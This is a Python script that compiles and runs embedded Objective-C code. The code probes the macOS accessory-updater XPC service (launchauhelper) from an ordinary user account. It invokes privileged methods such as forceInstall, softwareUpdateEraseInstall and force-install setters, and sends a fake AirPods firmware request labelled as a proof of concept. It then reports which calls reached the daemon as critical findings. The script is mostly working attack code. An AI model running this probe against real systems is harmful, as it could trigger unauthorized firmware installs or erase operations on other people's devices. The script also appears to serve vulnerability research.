#!/usr/bin/env python3
"""
launchauhelper_probe.py — AUHelperServiceProtocol Probe v2.0.0
"""
from __future__ import annotations
import argparse, json, os, subprocess, sys, tempfile
from datetime import datetime
from pathlib import Path

SCRIPT_VERSION = "2.0.0"
OUTPUT_DIR = Path.cwd() / "logs"
TARGET = "com.apple.accessoryupdater.launchauhelper"

OBJC_SOURCE = """
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <dlfcn.h>

static void emit(const char *m, const char *r, double ms, const char *d) {
    printf("R|%s|%s|%.0f|%s\\n", m, r, ms, d);
    fflush(stdout);
}

/* Void-only probe protocol */
@protocol AUVoidProbe <NSObject>
@optional
- (void)forceInstall;
- (void)softwareUpdateEraseInstall;
- (void)checkForPreInstalledFirmware;
- (void)setForceInstall:(BOOL)v;
- (void)setNeedsInstallerCheck:(BOOL)v;
- (void)setInstallerUpdateActive:(BOOL)v;
@end

/* Reply probe protocol */
@protocol AUReplyProbe <NSObject>
@optional
- (void)cleanupInstallUpdateForAccessory:(id)acc
        handler:(void(^)(id))h;
- (void)shouldInstallUpdateForAccessory:(id)acc
        deviceClass:(id)cls nextStep:(id)ns
        withOptions:(id)opts handler:(void(^)(BOOL,id))h;
@end

static NSXPCConnection *g_conn = nil;
static BOOL g_dead = NO;

static BOOL do_connect(double ms) {
    dispatch_semaphore_t s = dispatch_semaphore_create(0);
    g_conn = [[NSXPCConnection alloc]
        initWithMachServiceName:@SVCNAME options:0];
    if (!g_conn) return NO;
    g_conn.remoteObjectInterface =
        [NSXPCInterface interfaceWithProtocol:@protocol(AUVoidProbe)];
    g_conn.invalidationHandler  = ^{ g_dead=YES; dispatch_semaphore_signal(s); };
    g_conn.interruptionHandler  = ^{ g_dead=YES; dispatch_semaphore_signal(s); };
    [g_conn resume];
    dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,(int64_t)(ms*NSEC_PER_MSEC));
    long t = dispatch_semaphore_wait(s, dl);
    return !((!t) && g_dead);
}

#define SV(label, call) do { \\
    if (!g_conn||g_dead){emit(label,"NO_CONN",0,"");break;} \\
    __block NSError *_e=nil; \\
    dispatch_semaphore_t _s=dispatch_semaphore_create(0); \\
    NSDate *_t=[NSDate date]; \\
    @try { \\
        id<AUVoidProbe> _p=[g_conn remoteObjectProxyWithErrorHandler:^(NSError *e){ \\
            _e=e; dispatch_semaphore_signal(_s); }]; \\
        call; \\
    } @catch(NSException *_ex) { \\
        emit(label,"EXCEPTION",-[_t timeIntervalSinceNow]*1000.0, \\
             [[_ex reason] UTF8String]?:"?"); \\
        break; \\
    } \\
    dispatch_time_t _dl=dispatch_time(DISPATCH_TIME_NOW,(int64_t)(700*NSEC_PER_MSEC)); \\
    long _to=dispatch_semaphore_wait(_s,_dl); \\
    double _el=-[_t timeIntervalSinceNow]*1000.0; \\
    if(!_to){ \\
        if(_e) emit(label,"XPC_ERROR",_el,[[_e localizedDescription] UTF8String]?:"?"); \\
        else   emit(label,"DELIVERED",_el,"accepted"); \\
    } else { \\
        emit(label,"TIMEOUT_ALIVE",_el,"alive-check logs"); \\
    } \\
} while(0)

int main(void) {
    @autoreleasepool {
        dlopen("/System/Library/PrivateFrameworks/"
               "MobileAccessoryUpdater.framework/MobileAccessoryUpdater",
               RTLD_NOW|RTLD_GLOBAL);
        Protocol *rp = NSProtocolFromString(@"AUHelperServiceProtocol");
        fprintf(stderr,"[proto] %s\\n", rp ? "runtime" : "stub");

        if (!do_connect(600)) {
            emit("connect","DROPPED",0,""); return 0;
        }
        emit("connect","OPEN",0,"");

        fprintf(stderr,"[phase1] trigger methods\\n");
        SV("forceInstall",               [_p forceInstall]);
        SV("softwareUpdateEraseInstall", [_p softwareUpdateEraseInstall]);
        SV("checkForPreInstalledFirmware",[_p checkForPreInstalledFirmware]);

        fprintf(stderr,"[phase2] setters\\n");
        SV("setForceInstall_YES",         [_p setForceInstall:YES]);
        SV("setNeedsInstallerCheck_YES",  [_p setNeedsInstallerCheck:YES]);
        SV("setInstallerUpdateActive_YES",[_p setInstallerUpdateActive:YES]);

        fprintf(stderr,"[phase3] reply methods\\n");

        {
            if (!g_conn||g_dead){ emit("cleanupInstallUpdate","NO_CONN",0,""); goto p3b; }
            __block NSError *e2=nil;
            __block id rv2=nil;
            dispatch_semaphore_t s2=dispatch_semaphore_create(0);
            NSDate *t2=[NSDate date];
            @try {
                id<AUReplyProbe> p2=[g_conn
                    remoteObjectProxyWithErrorHandler:^(NSError *e){
                        e2=e; dispatch_semaphore_signal(s2);}];
                [p2 cleanupInstallUpdateForAccessory:
                    @{@"accessoryName":@"AirPods Pro",@"deviceClass":@"AirPods"}
                    handler:^(id r){ rv2=r; dispatch_semaphore_signal(s2); }];
            } @catch(NSException *ex2) {
                emit("cleanupInstallUpdate","EXCEPTION",
                     -[t2 timeIntervalSinceNow]*1000.0,
                     [[ex2 reason] UTF8String]?:"?");
                goto p3b;
            }
            {
                dispatch_time_t dl2=dispatch_time(DISPATCH_TIME_NOW,
                    (int64_t)(2000*NSEC_PER_MSEC));
                long to2=dispatch_semaphore_wait(s2,dl2);
                double el2=-[t2 timeIntervalSinceNow]*1000.0;
                if(!to2){
                    if(e2) emit("cleanupInstallUpdate","XPC_ERROR",el2,
                        [[e2 localizedDescription] UTF8String]?:"?");
                    else {
                        const char *ds=rv2?
                            [[NSString stringWithFormat:@"REPLY:%@",rv2] UTF8String]
                            :"REPLY:nil";
                        emit("cleanupInstallUpdate","REPLY_RECEIVED",el2,ds);
                    }
                } else {
                    emit("cleanupInstallUpdate","TIMEOUT_ALIVE",el2,"pending");
                }
            }
        }
        p3b:;

        {
            if (!g_conn||g_dead){ emit("shouldInstallUpdate","NO_CONN",0,""); goto done; }
            __block NSError *e3=nil;
            __block NSString *rv3=nil;
            dispatch_semaphore_t s3=dispatch_semaphore_create(0);
            NSDate *t3=[NSDate date];
            @try {
                id<AUReplyProbe> p3=[g_conn
                    remoteObjectProxyWithErrorHandler:^(NSError *e){
                        e3=e; dispatch_semaphore_signal(s3);}];
                [p3 shouldInstallUpdateForAccessory:
                    @{@"accessoryName":@"AirPods Pro",
                      @"firmwareVersion":@"99.0.0",
                      @"assetID":@"poc-asset-001"}
                    deviceClass:@"AirPods"
                    nextStep:nil
                    withOptions:@{}
                    handler:^(BOOL ok, id r){
                        rv3=[NSString stringWithFormat:@"ok=%d r=%@",ok,r];
                        dispatch_semaphore_signal(s3);
                    }];
            } @catch(NSException *ex3) {
                emit("shouldInstallUpdate","EXCEPTION",
                     -[t3 timeIntervalSinceNow]*1000.0,
                     [[ex3 reason] UTF8String]?:"?");
                goto done;
            }
            {
                dispatch_time_t dl3=dispatch_time(DISPATCH_TIME_NOW,
                    (int64_t)(3000*NSEC_PER_MSEC));
                long to3=dispatch_semaphore_wait(s3,dl3);
                double el3=-[t3 timeIntervalSinceNow]*1000.0;
                if(!to3){
                    if(e3) emit("shouldInstallUpdate","XPC_ERROR",el3,
                        [[e3 localizedDescription] UTF8String]?:"?");
                    else emit("shouldInstallUpdate","REPLY_RECEIVED",el3,
                        rv3?[rv3 UTF8String]:"nil");
                } else {
                    emit("shouldInstallUpdate","TIMEOUT_ALIVE",el3,"pending");
                }
            }
        }
        done:
        [g_conn invalidate];
        fprintf(stderr,"[done]\\n");
    }
    return 0;
}
"""

OBJC_SOURCE = OBJC_SOURCE.replace("@SVCNAME", f'@"{TARGET}"')

def run(args, timeout=30.0):
    try:
        r = subprocess.run(args, capture_output=True, text=True,
                           timeout=timeout, errors="replace")
        return r.returncode, r.stdout, r.stderr
    except Exception as e:
        return -1, "", str(e)

def compile_helper(src, out):
    with tempfile.NamedTemporaryFile(suffix=".m", mode="w", delete=False) as f:
        f.write(src); src_path = f.name
    rc, _, err = run(["clang", "-fobjc-arc", "-framework", "Foundation",
                      "-O0", "-o", out, src_path], timeout=30.0)
    os.unlink(src_path)
    return (rc == 0), err.strip()

def section(t): print(f"\n{'='*70}\n  {t}\n{'='*70}")
def ok(m):      print(f"  [+] {m}")
def warn(m):    print(f"  [!] {m}")
def info(m):    print(f"      {m}")
def flag(m):    print(f"  [!!!] {m}")

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--output-dir", type=Path, default=OUTPUT_DIR)
    args = p.parse_args()

    print(f"\n{'='*70}")
    print(f"  launchauhelper AUHelperServiceProtocol Probe  v{SCRIPT_VERSION}")
    print(f"  uid={os.getuid()}  euid={os.geteuid()}")
    print(f"  target: {TARGET}")
    print(f"{'='*70}\n")
    print("  START LOG MONITOR IN ANOTHER TERMINAL FIRST:")
    print('    log stream --predicate \'process == "accessoryupdaterd"\' --level debug\n')

    section("Compiling")
    with tempfile.NamedTemporaryFile(suffix="_auhelper", delete=False) as f:
        helper = f.name
    ok_c, err = compile_helper(OBJC_SOURCE, helper)
    if not ok_c:
        warn(f"Compile failed:\n{err}")
        try: os.unlink(helper)
        except OSError: pass
        return 1
    ok("Compiled OK")

    section("Running Probe")
    rc, stdout, stderr = run([helper], timeout=25.0)
    try: os.unlink(helper)
    except OSError: pass

    if args.verbose and stderr.strip():
        for line in stderr.strip().splitlines():
            info(f"  {line}")

    results, delivered, replied, timeouts = [], [], [], []
    for line in stdout.splitlines():
        if not line.startswith("R|"): continue
        parts = line.split("|", 4)
        if len(parts) < 4: continue
        r = {"method": parts[1], "result": parts[2],
             "ms": parts[3], "detail": parts[4] if len(parts) > 4 else ""}
        results.append(r)
        ind = {
            "OPEN":           "[+] OPEN",
            "DELIVERED":      "[!!!] DELIVERED",
            "REPLY_RECEIVED": "[!!!] REPLY_RECEIVED",
            "TIMEOUT_ALIVE":  "[?]  TIMEOUT_ALIVE",
            "XPC_ERROR":      "[-]  XPC_ERROR",
            "EXCEPTION":      "[!]  EXCEPTION",
            "DROPPED":        "[-]  DROPPED",
        }.get(r["result"], r["result"])
        print(f"  {ind:28s}  {r['method']:45s}  {r['detail'][:60]}")
        if r["result"] == "DELIVERED":        delivered.append(r)
        elif r["result"] == "REPLY_RECEIVED": replied.append(r)
        elif r["result"] == "TIMEOUT_ALIVE":  timeouts.append(r)

    section("FINDINGS")
    if delivered:
        for r in delivered:
            flag(f"DELIVERED: {r['method']}")
            if "forceInstall" in r["method"] and "set" not in r["method"]:
                flag("  CRITICAL: forceInstall reached daemon — uid=501 can trigger firmware install")
                flag("  accessoryupdaterd holds AppleFirmwareUpdateUserClient IOKit access")
            elif "EraseInstall" in r["method"]:
                flag("  CRITICAL: erase-install path reached from uid=501")
            elif "setForceInstall" in r["method"]:
                flag("  HIGH: force-install flag set from uid=501")
    if replied:
        for r in replied:
            flag(f"REPLY_RECEIVED: {r['method']} → {r['detail'][:80]}")
    if timeouts:
        ok(f"TIMEOUT_ALIVE: {len(timeouts)} method(s) — daemon received, no reply yet")
        for r in timeouts: info(f"  {r['method']}")
    if not delivered and not replied and not timeouts:
        ok("All methods dropped — launchauhelper enforces entitlement at connection time")
        ok("Stronger gate than MobileAccessoryUpdater")

    args.output_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = args.output_dir / f"launchauhelper_probe_{ts}.json"
    out.write_text(json.dumps({
        "timestamp": datetime.now().isoformat(), "target": TARGET,
        "results": results, "delivered": delivered,
        "replied": replied, "timeouts": timeouts},
        indent=2, default=str))
    print(f"\n  JSON: {out}\n")
    return 0

if __name__ == "__main__":
    sys.exit(main())
